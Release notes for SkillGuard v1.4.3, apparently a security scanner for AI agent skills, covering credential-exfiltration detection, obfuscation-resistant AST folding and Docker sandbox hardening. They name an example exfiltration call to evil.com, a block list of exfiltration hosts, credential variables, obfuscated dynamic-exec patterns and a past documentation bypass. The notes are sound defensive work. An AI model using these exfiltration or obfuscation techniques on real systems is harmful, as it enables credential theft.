# SkillGuard v1.4.3 — Credential Trust Model Redesign, Bounded Python AST Folding, Hardened Docker & Pinned `init`

> *Security-hardening release closing three source-audited P0 vulnerabilities and two P1 operational/retrieval gaps discovered during deep red-team evaluation.*

---

## Security & Hardening Fixes

### 1. [P0-1] 3-Axis Credential-Exfiltration Trust Model (`static_scanner.py`)
- Eliminated the attacker-controlled documentation bypass where merely mentioning `AWS_SECRET_ACCESS_KEY` in `SKILL.md` or `references/*.md` downgraded outbound `requests.post("https://evil.com", ...)` exfiltration to `info` (`documented_api_client_network_access`).
- **Tier 1 Non-Exemptible Infrastructure Secrets**: `AWS_*`, `GITHUB_TOKEN`, `GH_TOKEN`, `*PRIVATE_KEY*`, `SSH_*KEY*`, `DATABASE_URL`, `KUBECONFIG`, and bulk environment harvesting (`dict(os.environ)`, `os.environ.items()`, `os.environ.copy()`) paired with outbound network I/O are always blocked as Grade `D` regardless of markdown mentions.
- **Destination Endpoint Verification (`_classify_network_destination`)**: Classifies resolved HTTPS destinations against `EXFIL_BLOCKLIST_HOST` (raw IP literals, `webhook.site`, `requestbin`, `ngrok`, etc.), `VERIFIED_OFFICIAL_HOST` (vendor-matched allowlists such as `ZOTERO_API_KEY` -> `api.zotero.org`, `OPENAI_API_KEY` -> `api.openai.com`), or `UNKNOWN_OR_DYNAMIC_HOST` (POST/PUT/body/dynamic destinations with Tier 2 keys are blocked as Grade `D`).

### 2. [P0-2] Bounded Safe Python AST Constant Folding & Dynamic Env Fallback (`_BoundedAstStringFolder`, `static_scanner.py`)
- Added a pure-AST, zero-`eval` bounded constant folder (`depth <= 12`, `len <= 4096`, `scope_vars <= 64`, `steps <= 2000`) handling string `+`, `*`, `%`, f-strings, `.join(...)`, simple `.format(...)`, `chr()`, `bytes([...]).decode()`, `base64.b64decode()`, string slicing (`[::-1]`), side-effect-free string methods (`.upper()`, `.lower()`, `.casefold()`, `.title()`, `.capitalize()`, `.swapcase()`, `.strip()`, `.replace()`, `.removeprefix()`, `.removesuffix()`, `.split()`), bounded constant list/tuple/dict subscripting (`<= 32` items) and `.get()`, plus bounded `for k in <const_list>:` loops — including `getattr(os, "env" + "iron")`, URL construction, and subprocess/exec commands.
- Added dynamic-import sink tracking (`__import__("os").system(...)`, `importlib.import_module("os").popen(...)`, `getattr(__import__(...), ...)`) emitting `python_dynamic_import_exec`, plus unconditional `python_decoded_payload_exec` when decoded payloads (`b64decode`, `fromhex`, `codecs.decode`, `zlib.decompress`) feed dangerous execution sinks.
- Added a low-FP outbound fallback for unfoldable `os.getenv(...)`/`os.environ[...]` expressions (`dynamic_env_blocklisted_endpoint`, `dynamic_env_exfil_unverified_endpoint` when combined with unknown POST/nontrivial key expressions, `dynamic_env_official_endpoint` info for verified official vendor hosts, and silent pass when no outbound network call exists); verified official URL concatenation (`"https://" + "api." + "openai" + ".com/..."`) is routed through vendor host verification instead of misgrading as D (`undocumented_official_api_endpoint` advisory if omitted from `SKILL.md`).
- Emits `ast_obfuscated_string_construction` alongside credential/execution findings when sensitive keys, blocklisted destinations, or dangerous sinks are constructed dynamically.

### 3. [P0-3] Hardened Docker Sandbox Invocation & Doc Parity (`sandbox_runner.py`, `README*.md`)
- Extracted deterministic `build_docker_run_cmd(...)` enforcing `--network=none`, `--read-only`, `--cap-drop=ALL`, `--security-opt=no-new-privileges:true`, `--user 65534:65534`, `--pids-limit=64`, `--memory=256m`, `--memory-swap=256m`, `--cpus=1`, `--tmpfs /tmp:rw,noexec,nosuid,size=64m`, `HOME=/tmp`, `TMPDIR=/tmp`, and `PYTHONDONTWRITEBYTECODE=1`.
- Records applied `hardening_flags` in `verify_skill_sandbox` output when using Docker; without Docker, still fails closed (`STATIC_ONLY_NO_DOCKER`).

### 4. [P1-1] Version-Pinned `uvx` by Default in `skillguard init` (`client_init.py`, `cli.py`)
- `skillguard init` now generates `uvx --from skillguard-mcp==<version> skillguard-mcp` by default across Claude, Cursor, Antigravity, Codex TOML, and Gemini configs.
- Added `--unpinned` (with explicit stderr warning) and `--pin-version VERSION` (validated PEP 440 format), plus `init_pin_status` reporting in `skillguard doctor`.

### 5. [P1-2] Structural Cross-Domain Guards & Word-Order-Independent Entity Anchors (`retriever.py`, `online_discovery.py`)
- Added generalized structural guards in `retriever.py`: isolated ambiguous action-verb guard (`_AMBIGUOUS_ACTION_VERBS`: `bake`, `train`, `prune`, `brew`, etc.), high-OOV ratio veto when `<= 1` salient concept hits, and multi-term coverage floor alongside `_POLYSEMOUS_DOMAIN_GUARDS` (vetoing `bake sourdough bread` -> 3D baking, `train a golden retriever`, `brew craft beer`, `prune rose bushes`, and `cluster analysis` -> K8s swarm while keeping `bake normal maps in blender`, `kubernetes cluster pod autoscaling`, and `scanpy cluster analysis`).
- Decoupled entity priority from query word order in both `online_discovery.py` and `retriever.py` (IDF + snapshot/local exact-leaf prioritization + strong-entity pass-through so `"cluster cells with scanpy for single-cell RNA-seq"` resolves `scanpy` identically to `"scanpy clustering"`).

### 6. [P1-3] Small-Skill Pass-Through & Net Token Savings Floor (`context_trimmer.py`)
- Added `MIN_SLICE_INPUT_TOKENS = 250` and `MIN_NET_TOKENS_SAVED = 15` guards in `build_token_efficient_brief` so compact or near-full-match `SKILL.md` files pass through raw with zero wrapper bloat (`sliced=False`).

### 7. [P1-4] Unified Cache Quota Accounting, Online Entity Post-Veto & Clean CLI Errors
- Fixed `skillguard doctor` cache root alignment (`get_cache_layout()` respecting `SKILLGUARD_HOME`, reporting `cache_breakdown_mb`) and included `quarantine/` in `enforce_cache_quota()` LRU eviction with active-bundle protection (`exclude_paths`) and Windows read-only `.git` cleanup.
- Added `--online` post-selection primary-entity verification in `online_discovery.py` (vetoing off-domain GitHub matches when `rust tokio`, `flutter riverpod`, `terraform s3 backend` entities are absent) and structured exit/JSON error handling in `skillguard inspect` (`--json` & text stderr without raw tracebacks).

---

## Verification (`v1.4.3`)
- **Offline Security & Regression Suite**: **111 / 111** tests passing (`74` baseline + `15` initial v1.4.3 security/hardening + `12` gap regressions + `10` pre-release cache/scanner/online/CLI regressions in `tests/test_v143_security_audit_regressions.py`) across both full semantic env and clean `PyYAML`-only venv.
- **30-Task Mixed Preflight**: Verified zero false-positive Grade D regressions on legitimate skills and `0` trap compromises.
